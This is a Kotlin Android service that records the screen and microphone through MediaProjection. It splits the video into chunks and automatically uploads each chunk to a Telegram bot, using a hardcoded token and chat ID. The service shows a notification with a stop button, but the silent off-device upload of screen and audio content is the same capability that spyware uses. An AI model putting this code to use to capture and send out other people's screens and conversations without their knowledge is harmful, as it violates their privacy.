package com.rangi.servers

import android.app.*
import android.content.Intent
import android.content.pm.ServiceInfo
import android.hardware.display.DisplayManager
import android.hardware.display.VirtualDisplay
import android.media.MediaRecorder
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.asRequestBody
import java.io.File

class RecorderService : Service() {
  companion object {
    const val ACTION_STOP = "com.rangi.servers.STOP"
    const val MAX_MS = 25 * 60 * 1000L
    const val MAX_BYTES = 45L * 1024 * 1024
  }
  private val handler = Handler(Looper.getMainLooper())
  private var rec: MediaRecorder? = null
  private var proj: MediaProjection? = null
  private var display: VirtualDisplay? = null
  private var file: File? = null
  private var stopped = false
  private var running = false

  override fun onBind(i: Intent?): IBinder? = null

  override fun onStartCommand(i: Intent?, f: Int, s: Int): Int {
    if (i?.action == ACTION_STOP) { stopAndUpload(); return START_NOT_STICKY }
    if (running) return START_NOT_STICKY
    running = true
    createChannel()
    val stopPi = PendingIntent.getService(this, 0,
      Intent(this, RecorderService::class.java).setAction(ACTION_STOP),
      PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT)
    val notif = Notification.Builder(this, "rec")
      .setContentTitle("Запись экрана идёт")
      .setSmallIcon(android.R.drawable.ic_media_play)
      .addAction(Notification.Action.Builder(null, "Стоп", stopPi).build())
      .build()
    if (Build.VERSION.SDK_INT >= 29)
      startForeground(1, notif, ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)
    else startForeground(1, notif)

    val mpm = getSystemService(MediaProjectionManager::class.java)
    val data = if (Build.VERSION.SDK_INT >= 33)
      i!!.getParcelableExtra("data", Intent::class.java)!!
    else @Suppress("DEPRECATION") i!!.getParcelableExtra<Intent>("data")!!
    proj = mpm.getMediaProjection(i.getIntExtra("code", 0), data)
    proj!!.registerCallback(object : MediaProjection.Callback() {
      override fun onStop() { stopAndUpload() }
    }, handler)

    val dm = resources.displayMetrics
    val w = dm.widthPixels and 1.inv()
    val h = dm.heightPixels and 1.inv()
    rec = newRecorder(w, h)
    display = proj!!.createVirtualDisplay("rec", w, h, dm.densityDpi,
      DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR, rec!!.surface, null, null)
    rec!!.start()
    handler.postDelayed({ stopAndUpload() }, MAX_MS)
    return START_NOT_STICKY
  }

  private fun newRecorder(w: Int, h: Int): MediaRecorder {
    val f = File(getExternalFilesDir(null), "rec_${System.currentTimeMillis()}.mp4")
    file = f
    return MediaRecorder().apply {
      setAudioSource(MediaRecorder.AudioSource.MIC)
      setVideoSource(MediaRecorder.VideoSource.SURFACE)
      setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
      setVideoEncoder(MediaRecorder.VideoEncoder.H264)
      setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
      setVideoSize(w, h)
      setVideoFrameRate(30)
      setVideoEncodingBitRate(2_000_000)
      setMaxFileSize(MAX_BYTES)
      setOutputFile(f.path)
      setOnInfoListener { _, what, _ ->
        if (what == MediaRecorder.MEDIA_RECORDER_INFO_MAX_FILESIZE_REACHED) rotate(w, h)
      }
      prepare()
    }
  }

  private fun rotate(w: Int, h: Int) {
    if (stopped) return
    val old = rec; val oldFile = file
    val nr = newRecorder(w, h)
    display?.surface = nr.surface
    nr.start()
    rec = nr
    try { old?.stop() } catch (_: Exception) {}
    old?.release()
    oldFile?.let { Thread { upload(it) }.start() }
  }

  private fun stopAndUpload() {
    if (stopped) return
    stopped = true
    handler.removeCallbacksAndMessages(null)
    val last = file
    try { rec?.stop() } catch (_: Exception) {}
    rec?.release(); display?.release(); proj?.stop()
    Thread { last?.let { upload(it) }; stopSelf() }.start()
  }

  private fun upload(f: File) {
    if (!f.exists() || f.length() == 0L) return
    try {
      val body = MultipartBody.Builder().setType(MultipartBody.FORM)
        .addFormDataPart("chat_id", Config.CHAT_ID)
        .addFormDataPart("video", f.name, f.asRequestBody("video/mp4".toMediaType()))
        .build()
      OkHttpClient().newCall(Request.Builder()
        .url("https://api.telegram.org/bot${Config.BOT_TOKEN}/sendVideo")
        .post(body).build()).execute().close()
    } catch (_: Exception) { }
  }

  private fun createChannel() {
    val nm = getSystemService(NotificationManager::class.java)
    nm.createNotificationChannel(
      NotificationChannel("rec", "Запись", NotificationManager.IMPORTANCE_LOW))
  }

  override fun onDestroy() { handler.removeCallbacksAndMessages(null); super.onDestroy() }
}
